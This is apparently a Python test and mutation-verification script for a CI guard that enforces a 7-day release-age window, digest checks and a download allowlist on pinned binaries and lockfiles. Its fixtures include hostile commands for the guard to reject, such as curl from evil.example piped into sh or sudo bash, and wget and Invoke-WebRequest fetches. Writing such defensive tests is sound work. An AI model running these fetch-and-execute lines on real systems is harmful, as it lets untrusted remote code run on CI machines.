#!/usr/bin/env python3
"""R445: CI tool lockfiles and pinned CI binaries (.github/tools/markdownlint & .github/requirements) enforce 7-day cooling (#164).

Verifies static policy + CI wiring + behavioral boundary enforcement, and under
--mutation-verify proves every invariant rejects a targeted mutation.
"""

from __future__ import annotations

from datetime import datetime, timezone
import http.client
import importlib.util
from pathlib import Path
import re
import sys
import yaml

COOLING_SCRIPT = Path("scripts/ci/check-ci-tool-cooling.py")
LINT_WORKFLOW = Path(".github/workflows/lint.yml")
DEPENDABOT = Path(".github/dependabot.yml")


def load_module_from_source(source: str):
  spec = importlib.util.spec_from_loader("ci_tool_cooling_mut", loader=None)
  mod = importlib.util.module_from_spec(spec)
  exec(compile(source, str(COOLING_SCRIPT), "exec"), mod.__dict__)
  return mod



def expect_value_error(fn, message: str, reason: str = "") -> None:
  try:
    fn()
  except ValueError as exc:
    assert reason in str(exc), f"{message}: rejected for another reason: {exc}"
    return
  raise AssertionError(message)


def binary_texts(mod) -> dict[str, str]:
  texts: dict[str, str] = {}
  for spec in mod.CI_BINARIES.values():
    vv, sv = spec["version_var"], spec["sha_var"]
    url = spec["url_prefix"] + "linux.tgz" if spec.get("url_prefix") else \
      f"https://github.com/{spec['repo']}/releases/download/${{{vv}}}/asset-${{{vv}}}.tgz"
    texts[spec["workflow"]] = texts.get(spec["workflow"], "") + (
      f"        env:\n          {vv}: v1.0.0\n          {sv}: {'a' * 64}\n"
      f"        run: |\n          curl -fsSL -o /tmp/{vv}.bin \\\n            \"{url}\"\n"
      f"          echo \"${{{sv}}}  /tmp/{vv}.bin\" | sha256sum -c -\n"
    )
  return texts


def check_binaries(mod, cooling_src: str) -> None:
  # D-BINARY-TABLE: pinned CI binaries are parsed, aged against GitHub releases and fail closed.
  now = datetime(2026, 12, 2, 0, 0, 0, tzinfo=timezone.utc)
  for tool, repo in (("shellcheck", "koalaman/shellcheck"), ("helm", "helm/helm"), ("yq", "mikefarah/yq"),
                     ("kubeconform", "yannh/kubeconform"), ("crane", "google/go-containerregistry")):
    assert tool in mod.CI_BINARIES and mod.CI_BINARIES[tool]["repo"] == repo, f"CI_BINARIES missing {tool}"
  assert "parse_ci_binaries(current_texts, strict=True)" in cooling_src and \
    "parse_ci_binaries(base_texts, strict=False)" in cooling_src, "collect_entries must include pinned binaries on both sides"
  assert "repo_root / ACTIONS_DIR" in cooling_src and ".rglob(" in cooling_src, \
    "workflow and composite action files must be scanned recursively"
  texts = binary_texts(mod)
  base_pins = mod.parse_ci_binaries(texts)
  assert len(base_pins) == len(mod.CI_BINARIES), "every pinned binary must be parsed"
  lint = ".github/workflows/lint.yml"
  new_texts = dict(texts)
  new_texts[lint] = texts[lint].replace("SHELLCHECK_VERSION: v1.0.0", "SHELLCHECK_VERSION: v1.1.0")
  sc_asset = "asset-v1.1.0.tgz"
  bin_meta = {
    "github-release": {"koalaman/shellcheck": {"v1.1.0": "2026-11-28T00:00:00Z"}},
    "github-release-digests": {"koalaman/shellcheck": {"v1.1.0": {sc_asset: "sha256:" + "a" * 64}}},
  }
  cur = mod.parse_ci_binaries(new_texts)
  v_bin, c_bin = mod.evaluate_delta(base_pins, cur, metadata=bin_meta, now=now)
  assert c_bin == 1 and len(v_bin) == 1, f"young pinned binary must fail the gate, got {v_bin}"
  v_bin, c_bin = mod.evaluate_delta(base_pins, cur, metadata=bin_meta, now=datetime(2026, 12, 8, tzinfo=timezone.utc))
  assert c_bin == 1 and v_bin == [], f"mature pinned binary must pass, got {v_bin}"
  v_bin, _ = mod.evaluate_delta(base_pins, cur, metadata={}, now=now)
  assert len(v_bin) >= 1, "binary release lookup error must fail closed"
  assert mod.evaluate_delta(base_pins, base_pins, metadata={}, now=now) == ([], 0), "unchanged pins must not be checked"
  # D-ASSET-DIGEST: pinned sha must equal the GitHub asset digest; missing digest fails closed.
  old_day = datetime(2026, 12, 8, tzinfo=timezone.utc)
  wrong = {**bin_meta, "github-release-digests": {"koalaman/shellcheck": {"v1.1.0": {sc_asset: "sha256:" + "e" * 64}}}}
  v_bin, _ = mod.evaluate_delta(base_pins, cur, metadata=wrong, now=old_day)
  assert len(v_bin) == 1, "sha mismatch against the asset digest must fail"
  nodigest = {"github-release": bin_meta["github-release"]}
  v_bin, _ = mod.evaluate_delta(base_pins, cur, metadata=nodigest, now=old_day)
  assert len(v_bin) == 1, "missing asset digest must fail closed"
  # An exception waives only the age requirement, never the asset digest check.
  exc_map = {("github-release", "koalaman/shellcheck", "v1.1.0"): "emergency fix"}
  v_bin, _ = mod.evaluate_delta(base_pins, cur, metadata=bin_meta, now=now, exceptions=exc_map)
  assert v_bin == [], f"exempted binary pin with matching digest must pass, got {v_bin}"
  wrong_young = {**wrong, "github-release": bin_meta["github-release"]}
  v_bin, _ = mod.evaluate_delta(base_pins, cur, metadata=wrong_young, now=now, exceptions=exc_map)
  assert len(v_bin) == 1 and "digest" in v_bin[0], f"exempted binary pin with a mismatched digest must fail, got {v_bin}"
  # D-GH-FAILCLOSED: transport errors and non-object bodies are violations, never a traceback.
  class Resp:
    def __init__(self, body: bytes):
      self.body = body

    def __enter__(self):
      return self

    def __exit__(self, *exc):
      return False

    def read(self):
      return self.body

  def boom(exc):
    def fake(*args, **kwargs):
      raise exc
    return fake

  original_urlopen = mod.urllib.request.urlopen
  try:
    for label, fake in (
      ("OSError", boom(OSError("down"))),
      ("RemoteDisconnected", boom(http.client.RemoteDisconnected("closed"))),
      ("non-object JSON", lambda *a, **k: Resp(b"[]")),
    ):
      mod.urllib.request.urlopen = fake
      try:
        v_http, _ = mod.evaluate_delta(base_pins, cur, now=now)
      except Exception as exc:
        raise AssertionError(f"GitHub lookup {label} must be a violation, not {exc!r}") from exc
      assert v_http, f"GitHub lookup {label} must fail closed"
  finally:
    mod.urllib.request.urlopen = original_urlopen
  gh_cache = {("github-release", "koalaman/shellcheck@v1.1.0"): {"tag_name": "v1.1.0", "published_at": "2026-11-28T00:00:00Z"}}
  assert mod.lookup_release_time("github-release", "koalaman/shellcheck", "v1.1.0", None, gh_cache) == datetime(2026, 11, 28, tzinfo=timezone.utc), \
    "github-release lookup must read published_at"
  for flag in ("draft", "prerelease"):
    flagged = {("github-release", "koalaman/shellcheck@v1.1.0"): {**gh_cache[("github-release", "koalaman/shellcheck@v1.1.0")], flag: True}}
    try:
      mod.lookup_release_time("github-release", "koalaman/shellcheck", "v1.1.0", None, flagged)
    except KeyError:
      pass
    else:
      raise AssertionError(f"{flag} GitHub release must fail")
  # parse-time bypasses (each must raise ValueError)
  def with_lint(fn):
    return {**texts, lint: fn(texts[lint])}
  expect_value_error(lambda: mod.parse_ci_binaries(with_lint(lambda t: t.replace("HELM_VERSION:", "HELM_VER:"))),
                     "version moved to another variable name must fail")
  expect_value_error(lambda: mod.parse_ci_binaries(with_lint(lambda t: t + f"  NEW_SHA256: {'b' * 64}\n")),
                     "unregistered pinned binary must fail")
  expect_value_error(lambda: mod.parse_ci_binaries(with_lint(lambda t: t.replace("YQ_VERSION: v1.0.0", "YQ_VERSION: 1.0.0"))),
                     "release tag format mismatch must fail")
  expect_value_error(lambda: mod.parse_ci_binaries(with_lint(lambda t: t.replace("download/${YQ_VERSION}/", "download/v4.60.0/"))),
                     "download URL with a literal version must fail")
  expect_value_error(lambda: mod.parse_ci_binaries(with_lint(lambda t: t.replace("github.com/mikefarah/yq/", "github.com/evil/yq/"))),
                     "download URL pointing at another repo must fail")
  expect_value_error(lambda: mod.parse_ci_binaries(with_lint(lambda t: t.replace("get.helm.sh/helm-${HELM_VERSION}-", "get.helm.sh/helm-v9.9.9-"))),
                     "helm download URL with a literal version must fail")
  for label, extra in (
    ("inline checksum", f"  - run: echo {'c' * 64} | sha256sum -c -\n"),
    ("unregistered checksum check", "  - run: sha256sum -c /tmp/x.sha\n"),
    ("_CHECKSUM var", f"  TRIVY_CHECKSUM: {'c' * 64}\n"),
    ("lowercase key", f"  trivy_sha256: {'c' * 64}\n"),
    ("flow-style env", f"  env: {{TRIVY_SHA256: {'c' * 64}}}\n"),
    ("sha256: prefix", f"  TRIVY_SHA256: sha256:{'c' * 64}\n"),
    ("releases/latest", "  - run: curl -fsSL https://github.com/a/b/releases/latest/download/x\n"),
  ):
    expect_value_error(lambda extra=extra: mod.parse_ci_binaries(with_lint(lambda t: t + extra)), f"{label} must fail")
  expect_value_error(lambda: mod.parse_ci_binaries(with_lint(lambda t: t + "  - run: curl -fsSL https://github.com/a/b/releases/latest/download/x\n")),
                     "releases/latest must fail for its own reason", "unpinned releases/latest")
  expect_value_error(lambda: mod.parse_ci_binaries({**texts, ".github/actions/x/action.yml": f"  - run: echo {'c' * 64} | sha256sum -c -\n"}),
                     "composite action checksum literal must fail")


def check_downloads(mod) -> None:
  # D-DOWNLOAD-ALLOWLIST (#987): every fetch is a registered download of its verified file or allowlisted.
  lint = ".github/workflows/lint.yml"
  texts = binary_texts(mod)
  mod.parse_ci_binaries(texts)

  def with_lint(fn):
    return {**texts, lint: fn(texts[lint])}

  for label, extra, reason in (
    ("curl -o of an unregistered tool", "  - run: curl -fsSL -o /usr/local/bin/x https://github.com/a/b/releases/download/v1/x\n", "not a registered"),
    ("wget -O", "  - run: wget -O /tmp/z https://evil.example/z\n", "not a registered"),
    ("curl piped into sh", "  - run: curl -fsSL https://evil.example/i.sh | sh\n", "piped into a shell"),
    ("curl piped into sudo bash", "  - run: curl -fsSL https://evil.example/i.sh | sudo bash -s\n", "piped into a shell"),
    ("gh release download", "  - run: gh release download v1 -R a/b\n", "not a registered"),
    ("Invoke-WebRequest", "  - run: Invoke-WebRequest https://evil.example/z -OutFile z\n", "not a registered"),
    ("localhost allowlist entry does not cover a pipe", "  - run: curl -s -o /dev/null -w '%{http_code}' http://localhost:3000/api/health/live | sh\n", "piped into a shell"),
  ):
    expect_value_error(lambda extra=extra: mod.parse_ci_binaries(with_lint(lambda t: t + extra)), f"{label} must fail", reason)
  expect_value_error(lambda: mod.parse_ci_binaries({**texts, ".github/actions/x/action.yml": "  - run: curl -fsSL https://evil.example/i | bash\n"}),
                     "composite action fetch must fail", "piped into a shell")
  # the registered download must be the single, un-extended command of its verified file
  yq = mod.CI_BINARIES["yq"]
  url = f"https://github.com/{yq['repo']}/releases/download/${{{yq['version_var']}}}/asset-${{{yq['version_var']}}}.tgz"
  expect_value_error(lambda: mod.parse_ci_binaries(with_lint(lambda t: t.replace(f'"{url}"', f'"{url}" https://evil.example/e', 1))),
                     "a second URL on the registered download must fail", "not a registered")
  expect_value_error(lambda: mod.parse_ci_binaries(with_lint(lambda t: t.replace("        run: |\n", "        run: |\n          curl -fsSL -o /tmp/pre.bin https://evil.example/pre\n", 1))),
                     "an unregistered fetch before a registered one must fail", "not a registered")
  # download and check must share a step
  expect_value_error(lambda: mod.parse_ci_binaries(with_lint(lambda t: t.replace("        run: |\n          curl -fsSL -o /tmp/YQ_VERSION.bin", "      - name: split\n        run: |\n          curl -fsSL -o /tmp/YQ_VERSION.bin", 1)
                                                      .replace('          echo "${YQ_SHA256}', '      - name: check\n        run: |\n          true\n          true\n          true\n          echo "${YQ_SHA256}', 1))),
                     "download and check in different steps must fail", "same step")
  # verified file overwritten after its check
  chk = f'          echo "${{{yq["sha_var"]}}}  /tmp/{yq["version_var"]}.bin" | sha256sum -c -\n'
  assert chk in texts[lint], "fixture check line drifted"
  for label, cmd in (
    ("redirect", "echo evil > /tmp/YQ_VERSION.bin"),
    ("cp onto it", "cp /tmp/other /tmp/YQ_VERSION.bin"),
    ("mv onto it", "mv /tmp/other /tmp/YQ_VERSION.bin"),
    ("tee", "echo evil | tee /tmp/YQ_VERSION.bin"),
  ):
    expect_value_error(lambda cmd=cmd: mod.parse_ci_binaries(with_lint(lambda t: t.replace(chk, chk + f"          {cmd}\n", 1))),
                       f"{label} after the check must fail", "overwritten after its sha256sum")
  mod.parse_ci_binaries(with_lint(lambda t: t.replace(chk, chk + "          sudo install -m 0755 /tmp/YQ_VERSION.bin /usr/local/bin/yq\n", 1)))
  # allowlist: reason mandatory, entry scoped to its workflow and exact command
  saved = mod.CI_FETCH_ALLOWLIST
  extra = "  - run: curl -fsS http://localhost:8080/healthz\n"
  try:
    mod.CI_FETCH_ALLOWLIST = saved + [(lint, r"curl -fsS http://localhost:8080/healthz", "local health probe")]
    mod.parse_ci_binaries(with_lint(lambda t: t + extra))
    mod.CI_FETCH_ALLOWLIST = saved + [(".github/workflows/other.yml", r"curl -fsS http://localhost:8080/healthz", "local health probe")]
    expect_value_error(lambda: mod.parse_ci_binaries(with_lint(lambda t: t + extra)), "allowlist entry of another workflow must not apply", "not in CI_FETCH_ALLOWLIST")
    for reason in ("", "  "):
      mod.CI_FETCH_ALLOWLIST = saved + [(lint, r"curl -fsS http://localhost:8080/healthz", reason)]
      expect_value_error(lambda: mod.parse_ci_binaries(with_lint(lambda t: t + extra)), "allowlist entry with an empty reason must fail", "empty or invalid reason")
  finally:
    mod.CI_FETCH_ALLOWLIST = saved
  assert saved and all(r.strip() for _, _, r in saved), "shipped allowlist entries need a reason"


def check(cooling_src: str, lint_src: str, dependabot_src: str) -> None:
  m_days = re.search(r"^DEFAULT_COOLING_DAYS\s*=\s*(\d+)\s*$", cooling_src, re.M)
  assert m_days and int(m_days.group(1)) >= 7, "DEFAULT_COOLING_DAYS must be >= 7"
  assert 'NPM_LOCKFILE = ".github/tools/markdownlint/package-lock.json"' in cooling_src, \
    "NPM_LOCKFILE constant missing or drifted"
  assert 'PIP_REQUIREMENTS = ".github/requirements/research-evidence.txt"' in cooling_src, \
    "PIP_REQUIREMENTS constant missing or drifted"

  mod = load_module_from_source(cooling_src)
  assert mod.DEFAULT_COOLING_DAYS >= 7, "loaded DEFAULT_COOLING_DAYS < 7"

  pip_old = mod.parse_pip_requirements("jsonschema==4.25.1 --hash=sha256:" + "a" * 64)
  pip_new = mod.parse_pip_requirements("jsonschema==4.25.1 --hash=sha256:" + "b" * 64)
  v_hash, checked_hash = mod.evaluate_delta(
    pip_old, pip_new, metadata={"pip": {"jsonschema": {"4.25.1": "2026-11-28T00:00:00Z"}}},
    now=datetime(2026, 12, 2, 0, 0, 0, tzinfo=timezone.utc),
  )
  assert checked_hash == 1 and len(v_hash) == 1, "same-version pip hash change must be cooled"
  alias = mod.parse_npm_lockfile('{"packages":{"node_modules/alias":{"name":"real-package","version":"1.0.0"}}}')
  assert alias == {("npm", "real-package", "1.0.0")}, "npm alias must resolve the package's real name"
  try:
    mod.parse_pip_requirements("-r included.txt")
  except ValueError as exc:
    assert "options and includes are not allowed" in str(exc), "pip include rejection must be explicit"
  else:
    raise AssertionError("pip requirement includes/options must be rejected")
  pip_cache = {("pip", "jsonschema"): {"releases": {"4.25.1": [
    {"digests": {"sha256": "a" * 64}, "upload_time_iso_8601": "2026-11-01T00:00:00Z"},
    {"digests": {"sha256": "b" * 64}, "upload_time_iso_8601": "2026-12-01T00:00:00Z"},
    {"digests": {"sha256": "c" * 64}, "upload_time_iso_8601": "2026-12-02T00:00:00Z"},
  ]}}}
  latest = mod.lookup_release_time("pip", "jsonschema", "4.25.1", None, pip_cache, ("a" * 64, "b" * 64))
  assert latest == datetime(2026, 12, 1, tzinfo=timezone.utc), "pip age must ignore newer unpinned files and use latest pinned-file upload"

  try:
    mod.lookup_release_time("pip", "jsonschema", "4.25.1", None, pip_cache, ("a" * 64, "f" * 64))
  except KeyError:
    pass
  else:
    raise AssertionError("pip pinned hash matching no PyPI file must fail")

  try:
    space_pip = mod.parse_pip_requirements(
      "jsonschema==4.25.1 --hash=sha256:" + "a" * 64 + " --hash sha256:" + "B" * 64
    )
    space_only = mod.parse_pip_requirements("jsonschema==4.25.1 --hash sha256:" + "A" * 64)
  except ValueError as exc:
    raise AssertionError(f"space-form --hash must be parsed, not rejected: {exc}") from exc
  assert space_pip == {("pip", "jsonschema", "4.25.1", ("a" * 64, "b" * 64))}, \
    "space-form --hash must not be ignored alongside --hash="
  assert space_only == {("pip", "jsonschema", "4.25.1", ("a" * 64,))}, \
    "space-form --hash must parse and lowercase digest"

  for bad_algo_line in (
    "jsonschema==4.25.1 --hash=sha256:" + "a" * 64 + " --hash=sha512:" + "b" * 128,
    "jsonschema==4.25.1 --hash=sha256:" + "a" * 64 + " --hash=sha512:" + "b" * 64,
  ):
    try:
      mod.parse_pip_requirements(bad_algo_line)
    except ValueError:
      pass
    else:
      raise AssertionError("non-sha256 pip hash algorithm must be rejected")

  missing_ts_cache = {("pip", "jsonschema"): {"releases": {"4.25.1": [
    {"digests": {"sha256": "a" * 64}, "upload_time_iso_8601": "2026-11-01T00:00:00Z"},
    {"digests": {"sha256": "b" * 64}},
  ]}}}
  try:
    mod.lookup_release_time("pip", "jsonschema", "4.25.1", None, missing_ts_cache, ("a" * 64, "b" * 64))
  except ValueError:
    pass
  else:
    raise AssertionError("pinned PyPI file missing upload_time_iso_8601 must fail closed")

  try:
    mod.parse_npm_lockfile('{"packages":{"node_modules/alias":{"name":123,"version":"1.0.0"}}}')
  except ValueError:
    pass
  else:
    raise AssertionError("non-string npm name must fail closed")

  scoped_ok = mod.parse_npm_lockfile(
    '{"packages":{"node_modules/alias":{"name":"@scope/real","version":"1.0.0","resolved":"https://registry.npmjs.org/@scope/real/-/real-1.0.0.tgz"}}}'
  )
  assert scoped_ok == {("npm", "@scope/real", "1.0.0")}, "scoped npm alias with matching resolved URL must pass"
  try:
    mod.parse_npm_lockfile(
      '{"packages":{"node_modules/alias":{"name":"@scope/real","version":"1.0.0","resolved":"https://evil.example/real-1.0.0.tgz"}}}'
    )
  except ValueError:
    pass
  else:
    raise AssertionError("npm resolved URL mismatch must fail closed")

  now = datetime(2026, 12, 2, 0, 0, 0, tzinfo=timezone.utc)
  meta = {
    "npm": {"markdownlint-cli": {"0.50.0": "2026-11-28T00:00:00Z", "0.49.9": "2026-11-24T00:00:00Z"}},
    "pip": {"jsonschema": {"4.25.2": "2026-11-28T00:00:00Z", "4.25.1": "2026-11-24T00:00:00Z"}},
  }
  base = {("npm", "markdownlint-cli", "0.49.0"), ("pip", "jsonschema", "4.25.0")}

  v_young, _ = mod.evaluate_delta(
    base, {("npm", "markdownlint-cli", "0.50.0"), ("pip", "jsonschema", "4.25.2")}, metadata=meta, now=now,
  )
  assert len(v_young) == 2, f"expected 2 young violations, got {v_young}"

  v_old, _ = mod.evaluate_delta(
    base, {("npm", "markdownlint-cli", "0.49.9"), ("pip", "jsonschema", "4.25.1")}, metadata=meta, now=now,
  )
  assert v_old == [], f"expected mature versions to pass, got {v_old}"

  v_missing, _ = mod.evaluate_delta(
    base, {("pip", "jsonschema", "9.9.9")}, metadata=meta, now=now,
  )
  assert len(v_missing) == 1, f"missing timestamp must fail closed, got {v_missing}"

  v_empty_exc, _ = mod.evaluate_delta(
    base, {("npm", "markdownlint-cli", "0.50.0")}, metadata=meta, now=now,
    exceptions={("npm", "markdownlint-cli", "0.50.0"): "  "},
  )
  assert len(v_empty_exc) == 1, f"empty exception reason must fail, got {v_empty_exc}"

  try:
    check_binaries(mod, cooling_src)
  except (ValueError, KeyError) as exc:
    raise AssertionError(f"pinned CI binary checks crashed instead of asserting: {exc!r}") from exc
  try:
    check_downloads(mod)
  except Exception as exc:
    if isinstance(exc, AssertionError):
      raise
    raise AssertionError(f"CI download guard checks crashed instead of asserting: {exc!r}") from exc


  wf = yaml.safe_load(lint_src)
  jobs = wf.get("jobs", {}) if isinstance(wf, dict) else {}
  job = jobs.get("ci-deps-cooling")
  assert isinstance(job, dict), "lint.yml missing jobs.ci-deps-cooling"
  steps = job.get("steps", [])
  has_full_checkout = any(
    isinstance(s, dict)
    and str(s.get("uses", "")).startswith("actions/checkout@")
    and isinstance(s.get("with"), dict)
    and s["with"].get("fetch-depth") == 0
    for s in steps
  )
  assert has_full_checkout, "ci-deps-cooling must checkout with fetch-depth: 0"
  has_cooling_run = any(
    isinstance(s, dict) and "scripts/ci/check-ci-tool-cooling.py" in str(s.get("run", ""))
    for s in steps
  )
  assert has_cooling_run, "ci-deps-cooling must run scripts/ci/check-ci-tool-cooling.py"
  assert "permissions" not in job and wf.get("permissions") == {"contents": "read"}, \
    "ci-deps-cooling must not widen permissions beyond workflow-level contents: read"
  assert any(
    isinstance(s, dict) and isinstance(s.get("env"), dict) and s["env"].get("GITHUB_TOKEN") == "${{ github.token }}"
    and "check-ci-tool-cooling.py" in str(s.get("run", ""))
    for s in steps
  ), "ci-deps-cooling gate step must pass GITHUB_TOKEN for GitHub release lookups"

  dep = yaml.safe_load(dependabot_src)
  updates = dep.get("updates", []) if isinstance(dep, dict) else []
  dirs = {(u.get("package-ecosystem"), u.get("directory")) for u in updates if isinstance(u, dict)}
  assert ("npm", "/.github/tools/markdownlint") in dirs, "dependabot missing npm /.github/tools/markdownlint"
  assert ("pip", "/.github/requirements") in dirs, "dependabot missing pip /.github/requirements"
  assert not any(isinstance(u, dict) and "cooldown" in u for u in updates), \
    "dependabot.yml must not set cooldown (breaks transitive updates)"


def once(src: str, old: str, new: str) -> str:
  assert src.count(old) == 1, f"mutation target must occur exactly once, found {src.count(old)}: {old!r}"
  return src.replace(old, new, 1)


MUTATIONS = {
  "cooling window lowered below 7 days": lambda c, l, d: (
    c.replace("DEFAULT_COOLING_DAYS = 7", "DEFAULT_COOLING_DAYS = 2", 1), l, d,
  ),
  "npm lockfile path dropped": lambda c, l, d: (
    c.replace('NPM_LOCKFILE = ".github/tools/markdownlint/package-lock.json"', 'NPM_LOCKFILE = "none.json"', 1), l, d,
  ),
  "pip requirements path dropped": lambda c, l, d: (
    c.replace('PIP_REQUIREMENTS = ".github/requirements/research-evidence.txt"', 'PIP_REQUIREMENTS = "none.txt"', 1), l, d,
  ),
  "missing timestamp silently skipped": lambda c, l, d: (
    c.replace('violations.append(f"{label}: failed to verify release age: {exc}")', "pass", 1), l, d,
  ),
  "empty exception reason allowed": lambda c, l, d: (
    c.replace("if not isinstance(reason, str) or not reason.strip():", "if False:", 1), l, d,
  ),
  "pip pinned hash change omitted from delta": lambda c, l, d: (
    c.replace("hashes = extract_pip_hashes(line)", 'hashes = ("mutated",)', 1), l, d,
  ),
  "pip include options silently skipped": lambda c, l, d: (
    c.replace('raise ValueError(f"pip requirement options and includes are not allowed: {line}")', 'continue', 1), l, d,
  ),
  "npm alias uses alias key": lambda c, l, d: (
    c.replace('if "name" in meta:', 'if False:', 1), l, d,
  ),
  "pip age uses oldest release upload": lambda c, l, d: (
    c.replace('return max(timestamps)', 'return min(timestamps)', 1), l, d,
  ),
  "pip hash filter includes unpinned files": lambda c, l, d: (
    c.replace('if isinstance(sha256, str) and sha256.lower() in expected_hashes:', 'if isinstance(sha256, str):', 1), l, d,
  ),
  "pip pinned hash matching no PyPI file accepted": lambda c, l, d: (
    c.replace('if not matched_files or not expected_hashes.issubset(matched_hashes):', 'if not matched_files:', 1), l, d,
  ),
  "pip space-form --hash ignored": lambda c, l, d: (
    c.replace(
      '    if tok == "--hash":\n'
      '      if idx + 1 >= len(tokens):\n'
      '        raise ValueError(f"pip requirement --hash missing value: {line}")\n'
      '      hash_spec = tokens[idx + 1]\n'
      '      idx += 2\n',
      '    if tok == "--hash":\n'
      '      idx += 2\n'
      '      continue\n',
      1,
    ), l, d,
  ),
  "pip non-sha256 algorithm accepted": lambda c, l, d: (
    c.replace('if algo.lower() != "sha256":', 'if False:', 1), l, d,
  ),
  "pip missing upload_time_iso_8601 silently skipped": lambda c, l, d: (
    c.replace('raise ValueError(f"missing upload_time_iso_8601 on pinned PyPI file for {name}=={version}")', 'continue', 1), l, d,
  ),
  "npm non-string name silently dropped": lambda c, l, d: (
    c.replace('raise ValueError(f"npm lockfile entry {key!r} has non-string or empty name: {raw_name!r}")', 'continue', 1), l, d,
  ),
  "npm resolved URL mismatch allowed": lambda c, l, d: (
    c.replace('if not isinstance(resolved, str) or resolved != expected:', 'if False:', 1), l, d,
  ),
  "binary coverage removed from delta": lambda c, l, d: (
    c.replace("    | parse_ci_binaries(current_texts, strict=True)\n", "", 1), l, d,
  ),
  "unregistered pinned binary accepted": lambda c, l, d: (
    c.replace('raise ValueError(f"unregistered pinned binary', 'continue; raise ValueError(f"unregistered pinned binary', 1), l, d,
  ),
  "binary tag format not enforced": lambda c, l, d: (
    c.replace('if not re.fullmatch(spec["tag_re"], versions[0]):', "if False:", 1), l, d,
  ),
  "binary missing pin not fatal": lambda c, l, d: (
    c.replace("      if strict:\n        raise\n", "      pass\n", 1), l, d,
  ),
  "github-release lookup unsupported branch removed": lambda c, l, d: (
    c.replace('if ecosystem == "github-release":', 'if False:', 1), l, d,
  ),
  "github release draft accepted": lambda c, l, d: (
    c.replace(' or rel.get("draft") is True', "", 1), l, d,
  ),
  "binary download URL binding removed": lambda c, l, d: (
    c.replace("if not url.startswith(prefix):", "if False:", 1), l, d,
  ),
  "binary download URL accepts any github repo": lambda c, l, d: (
    c.replace('prefix = spec.get("url_prefix") or f"https://github.com/{spec[\'repo\']}/releases/download/${{{spec[\'version_var\']}}}/"', 'prefix = spec.get("url_prefix") or "https://github.com/"', 1), l, d,
  ),
  "asset digest check skipped": lambda c, l, d: (
    c.replace('if eco == "github-release" and len(item) > 4 and item[4]:', "if False:", 1), l, d,
  ),
  "exception waives asset digest check": lambda c, l, d: (
    c.replace('    if eco == "github-release" and len(item) > 4 and item[4]:\n      try:\n        verify_asset_digest(name, version, item[4], hashes[0], metadata, cache)\n      except (KeyError, ValueError, OSError, http.client.HTTPException) as exc:\n        violations.append(f"{label}: release asset digest check failed: {exc}")\n\n    if pkg_key in exempt_map:',
              '    if pkg_key in exempt_map:', 1).replace(
      '        print(f"  ~ {label} exempt: {reason}", file=sys.stderr)\n      continue\n',
      '        print(f"  ~ {label} exempt: {reason}", file=sys.stderr)\n      continue\n\n    if eco == "github-release" and len(item) > 4 and item[4]:\n      try:\n        verify_asset_digest(name, version, item[4], hashes[0], metadata, cache)\n      except (KeyError, ValueError, OSError, http.client.HTTPException) as exc:\n        violations.append(f"{label}: release asset digest check failed: {exc}")\n', 1), l, d,
  ),
  "asset digest mismatch accepted": lambda c, l, d: (
    c.replace('if raw[len("sha256:"):].lower() != sha256:', "if False:", 1), l, d,
  ),
  "github prerelease accepted": lambda c, l, d: (
    c.replace(' or rel.get("prerelease") is True', "", 1), l, d,
  ),
  "release lookup OSError not caught": lambda c, l, d: (
    c.replace('except (KeyError, ValueError, OSError, http.client.HTTPException) as exc:\n      violations.append(f"{label}: failed to verify', 'except (KeyError, ValueError) as exc:\n      violations.append(f"{label}: failed to verify', 1), l, d,
  ),
  "asset digest lookup OSError not caught": lambda c, l, d: (
    c.replace('except (KeyError, ValueError, OSError, http.client.HTTPException) as exc:\n        violations.append(f"{label}: release asset digest', 'except (KeyError, ValueError) as exc:\n        violations.append(f"{label}: release asset digest', 1), l, d,
  ),
  "non-object GitHub JSON accepted": lambda c, l, d: (
    c.replace('if not isinstance(data, dict):\n    raise ValueError(f"unexpected non-object', 'if False:\n    raise ValueError(f"unexpected non-object', 1), l, d,
  ),
  "64-hex checksum literal scan removed": lambda c, l, d: (
    c.replace("if HEX64_RE.search(line) and not (", "if False and not (", 1), l, d,
  ),
  "checksum check without registered pin accepted": lambda c, l, d: (
    c.replace("if SHA_CHECK_RE.search(line) and not any(", "if False and not any(", 1), l, d,
  ),
  "releases/latest download accepted": lambda c, l, d: (
    c.replace('if re.search(r"https?://', 'if False and re.search(r"https?://', 1), l, d,
  ),
  "composite actions not scanned": lambda c, l, d: (
    c.replace("for d in (workflows_dir, repo_root / ACTIONS_DIR)", "for d in (workflows_dir,)", 1), l, d,
  ),
  "workflow scan not recursive": lambda c, l, d: (
    c.replace(".rglob(", ".glob(", 1), l, d,
  ),
  "download scan removed": lambda c, l, d: (
    once(c, "    _scan_downloads(path, text)\n", ""), l, d,
  ),
  "unlisted fetch accepted (allowlist match always true)": lambda c, l, d: (
    once(c, "if any(re.fullmatch(rx, seg.strip()) for rx, _ in allow):", "if True:"), l, d,
  ),
  "allowlist entries of other workflows apply": lambda c, l, d: (
    once(c, "for wf, rx, reason in CI_FETCH_ALLOWLIST if wf == path]", "for wf, rx, reason in CI_FETCH_ALLOWLIST]"), l, d,
  ),
  "allowlist empty reason accepted": lambda c, l, d: (
    once(c, 'raise ValueError(f"CI_FETCH_ALLOWLIST entry for {wf} has an empty or invalid reason: {rx!r}")', "continue"), l, d,
  ),
  "pipe into a shell not named": lambda c, l, d: (
    once(c, "if SHELL_PIPE_RE.search(line) else", "if False else"), l, d,
  ),
  "registered download may carry a second URL": lambda c, l, d: (
    once(c, "and len(urls) == 1 and ", "and "), l, d,
  ),
  "download and check may be in different steps": lambda c, l, d: (
    once(c, " or d[0] != c[0] or d[1] >= c[1]:", " or d[1] >= c[1]:"), l, d,
  ),
  "post-verify overwrite check removed": lambda c, l, d: (
    once(c, "if _writes_to(line, f):", "if False:"), l, d,
  ),
  "post-verify redirect not detected": lambda c, l, d: (
    once(c, 'if re.search(r">{1,2}\\s*" + q', 'if False and re.search(r">{1,2}\\s*" + q'), l, d,
  ),
  "post-verify cp/mv destination not detected": lambda c, l, d: (
    once(c, "if args and args[-1] == f:", "if False:"), l, d,
  ),
  "post-verify tee not detected": lambda c, l, d: (
    once(c, 'if re.search(r"(?<![\\w-])(?:tee|truncate|dd)', 'if False and re.search(r"(?<![\\w-])(?:tee|truncate|dd)'), l, d,
  ),
  "gate step GITHUB_TOKEN removed": lambda c, l, d: (
    c, l.replace("GITHUB_TOKEN: ${{ github.token }}", "UNUSED: x", 1), d,
  ),
  "ci-deps-cooling permissions widened": lambda c, l, d: (
    c, l.replace("  ci-deps-cooling:\n    name: CI tool lockfiles cooling window\n", "  ci-deps-cooling:\n    name: CI tool lockfiles cooling window\n    permissions:\n      contents: write\n", 1), d,
